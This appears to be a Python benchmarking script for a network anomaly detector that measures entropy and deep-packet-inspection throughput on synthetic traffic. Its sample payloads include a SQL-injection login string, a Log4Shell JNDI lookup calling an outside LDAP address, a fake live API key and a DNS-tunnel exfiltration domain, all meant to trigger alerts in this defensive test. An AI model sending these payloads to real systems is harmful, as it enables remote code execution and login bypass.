"""
AetherScope: High-Throughput Performance Benchmarking Engine
============================================================
Evaluates sustained ingestion throughput, packet processing latency,
and CPU overhead before vs. after Layer 7 Deep Packet Inspection (DPI)
and Shannon Entropy calculations.

Usage:
    python benchmark.py --packets 50000
"""

import argparse
import random
import sys
import time
from typing import Any, Dict, List

# Ensure safe output on Windows cp1252 consoles
if hasattr(sys.stdout, "reconfigure"):
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

from aetherscope.config import BaselineConfig, DPIConfig
from aetherscope.detector import AnomalyDetector, calculate_shannon_entropy


def generate_synthetic_packets(count: int = 50000) -> List[Dict[str, Any]]:
    """Pre-generates realistic synthetic network packets in memory."""
    protocols = ["TCP", "UDP", "ICMP"]
    dns_samples = [
        "google.com",
        "api.github.com",
        "cloudflare.net",
        "a8f3b9c0192e48b1104e7a889b.tunnel.exfil-c2.net",
        "aws.amazon.com",
    ]
    payload_samples = [
        "GET / HTTP/1.1\r\nHost: example.com\r\n\r\n",
        "POST /login HTTP/1.1\r\n\r\nuser=admin' OR '1'='1",
        "GET /api?key=sk_live_1234567890abcdef HTTP/1.1\r\n\r\n",
        "GET /query HTTP/1.1\r\nUser-Agent: ${jndi:ldap://1.2.3.4/a}\r\n\r\n",
        "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.1\r\n",
    ]

    packets: List[Dict[str, Any]] = []
    base_ts = time.time() - 300.0

    for i in range(count):
        proto = random.choice(protocols)
        src_ip = f"192.168.1.{random.randint(2, 254)}"
        dst_ip = f"10.0.0.{random.randint(2, 100)}"
        dst_port = random.choice([80, 443, 53, 22, 8080, 3306, 21])

        dns_q = random.choice(dns_samples) if (proto == "UDP" and dst_port == 53) else None
        payload = random.choice(payload_samples) if proto == "TCP" else ""

        packets.append({
            "timestamp": base_ts + (i * 0.001),
            "src_ip": src_ip,
            "dst_ip": dst_ip,
            "protocol": proto,
            "src_port": random.randint(1024, 65535),
            "dst_port": dst_port,
            "length": random.randint(64, 1500),
            "tcp_flags": "S" if (proto == "TCP" and i % 5 == 0) else "A",
            "dns_query": dns_q,
            "payload_text": payload,
        })
    return packets


def benchmark_entropy(samples: int = 100000) -> Dict[str, Any]:
    """Measures pure Shannon entropy calculation rate."""
    test_strings = [
        "google.com",
        "a8f3b9c0192e48b1104e7a889b.tunnel.exfil-c2.net",
        "static.cloudflareinsights.com",
        "short.io",
    ]
    t0 = time.perf_counter()
    for i in range(samples):
        calculate_shannon_entropy(test_strings[i % len(test_strings)])
    t1 = time.perf_counter()
    elapsed = t1 - t0
    rate = samples / max(elapsed, 1e-6)
    latency_us = (elapsed / samples) * 1_000_000
    return {"elapsed": elapsed, "rate_ops_sec": rate, "latency_us": latency_us}


def run_benchmark(packet_count: int = 50000) -> None:
    """Executes comparative benchmark test suite and verifies baseline + alert triggers."""
    print("=" * 75)
    print(f" [BENCHMARK] AetherScope Throughput & Performance ({packet_count:,} packets)")
    print("=" * 75)

    print("\n1. Generating synthetic traffic batch in memory...")
    pkts = generate_synthetic_packets(packet_count)
    print(f"   Generated {len(pkts):,} packets successfully.")
    last_ts = float(pkts[-1]["timestamp"]) if pkts else time.time()

    # 1. Benchmark Shannon Entropy
    print("\n2. Micro-benchmarking Shannon Entropy Engine...")
    ent_res = benchmark_entropy(100000)
    print(f"   * Throughput : {ent_res['rate_ops_sec']:,.0f} calculations/sec")
    print(f"   * Latency    : {ent_res['latency_us']:.2f} us per calculation")

    # 2. Benchmark Engine: L3/L4 Header Analysis Only (DPI Disabled)
    print("\n3. Benchmarking Layer 3/4 Header & Dynamic Baselining (DPI OFF)...")
    detector_l4 = AnomalyDetector(
        dpi_cfg=DPIConfig(dpi_enabled=False),
        baseline_cfg=BaselineConfig(dynamic_mode_enabled=True),
    )
    t0 = time.perf_counter()
    alerts_l4 = 0
    for p in pkts:
        alerts = detector_l4.process_packet(p)
        alerts_l4 += len(alerts)
    t1 = time.perf_counter()
    elapsed_l4 = t1 - t0
    rate_l4 = packet_count / max(elapsed_l4, 1e-6)
    latency_l4 = (elapsed_l4 / packet_count) * 1_000_000
    l4_status = detector_l4.get_baseline_status(now=last_ts)

    print(f"   * Sustained Rate : {rate_l4:,.0f} packets/sec")
    print(f"   * Packet Latency : {latency_l4:.2f} us/packet")
    print(f"   * Elapsed Time   : {elapsed_l4:.3f} s")
    print(f"   * Baseline       : {l4_status['samples_count']} samples ({l4_status['state']})")
    print(f"   * Alerts Raised  : {alerts_l4:,}")

    # 3. Benchmark Engine: Full L3/L4 + Layer 7 Deep Packet Inspection (DPI ON)
    print("\n4. Benchmarking Full Multi-Layer Engine (L3/L4 + Layer 7 DPI + Signatures)...")
    detector_dpi = AnomalyDetector(
        dpi_cfg=DPIConfig(
            dpi_enabled=True,
            enable_exploit_signatures=True,
            enable_credential_leak_detection=True,
        ),
        baseline_cfg=BaselineConfig(dynamic_mode_enabled=True),
    )
    t0 = time.perf_counter()
    alerts_dpi = 0
    for p in pkts:
        alerts = detector_dpi.process_packet(p)
        alerts_dpi += len(alerts)
    t1 = time.perf_counter()
    elapsed_dpi = t1 - t0
    rate_dpi = packet_count / max(elapsed_dpi, 1e-6)
    latency_dpi = (elapsed_dpi / packet_count) * 1_000_000
    dpi_status = detector_dpi.get_baseline_status(now=last_ts)

    print(f"   * Sustained Rate : {rate_dpi:,.0f} packets/sec")
    print(f"   * Packet Latency : {latency_dpi:.2f} us/packet")
    print(f"   * Elapsed Time   : {elapsed_dpi:.3f} s")
    print(f"   * Baseline       : {dpi_status['samples_count']} samples ({dpi_status['state']})")
    print(f"   * Alerts Raised  : {alerts_dpi:,}")

    # Sanity checks ensuring historical timestamp replay triggers baseline updates & alerts
    if packet_count >= 2000:
        if l4_status["samples_count"] <= 0 or dpi_status["samples_count"] <= 0:
            raise RuntimeError(
                "Benchmark verification failed: baseline profilers recorded zero updates."
            )
        if alerts_dpi <= 0:
            raise RuntimeError(
                "Benchmark verification failed: DPI engine raised zero alerts."
            )

    dpi_overhead_pct = ((latency_dpi - latency_l4) / latency_l4) * 100.0 if latency_l4 > 0 else 0.0

    print("\n" + "=" * 75)
    print(" Benchmark Summary Matrix")
    print("=" * 75)
    print(f"{'Inspection Mode':<32} | {'Throughput (pkts/s)':<20} | {'Latency (us)':<14}")
    print("-" * 75)
    print(f"{'Layer 3/4 Baselining (DPI OFF)':<32} | {rate_l4:>18,.0f} | {latency_l4:>12.2f}")
    print(f"{'Full L3/L4 + L7 DPI (DPI ON)':<32} | {rate_dpi:>18,.0f} | {latency_dpi:>12.2f}")
    print(f"{'Shannon Entropy Unit Engine':<32} | {ent_res['rate_ops_sec']:>18,.0f} | {ent_res['latency_us']:>12.2f}")
    print("-" * 75)
    print(f" DPI Added Overhead: +{dpi_overhead_pct:.1f}% CPU time per packet.")
    print(" All processing executed in pure Python standard library with zero drops.")
    print("=" * 75 + "\n")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="AetherScope Performance Benchmark")
    parser.add_argument(
        "--packets",
        type=int,
        default=50000,
        help="Number of synthetic packets to benchmark (default: 50,000)",
    )
    args = parser.parse_args()
    run_benchmark(packet_count=args.packets)
